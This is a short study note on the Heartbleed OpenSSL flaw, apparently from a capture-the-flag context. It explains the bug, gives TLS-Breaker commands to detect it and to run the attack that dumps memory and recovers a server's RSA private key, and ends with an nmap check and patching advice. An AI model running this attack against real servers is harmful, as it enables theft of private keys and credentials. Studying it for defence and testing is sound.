# Heartbleed (CVE-2014-0160)

OpenSSL 1.0.1 to 1.0.1f: the TLS Heartbeat extension does not validate the payload length the client claims. Send a small payload with a large length field and the server returns up to that many bytes of its own memory, which can include the private key, credentials, and session data.

```
heartbeat: ("HackTheBox", length=1024)  ->  server returns 1024 bytes from memory
```

## Tool (TLS-Breaker, JDK 11)

```sh
java -jar apps/heartbleed-1.0.1.jar -connect IP:443                              # detect
java -jar apps/heartbleed-1.0.1.jar -connect IP:443 -executeAttack -heartbeats 10   # dump + auto-recover key
```

- The attack is non-deterministic, rerun if it fails; raise `-heartbeats` to pull more memory.
- The `Could not parse` / `ParserException` WARN lines are the leaked (malformed) response, not a tool error.
- On success it reconstructs `p`, `q`, `phi`, `d` and prints the `-----BEGIN RSA PRIVATE KEY-----` PEM.
- Detect with nmap too: `nmap -p 443 --script ssl-heartbleed IP`.

## Prevention

Upgrade OpenSSL off the 1.0.1–1.0.1f range. It is purely an implementation bug, so patching the library is sufficient.
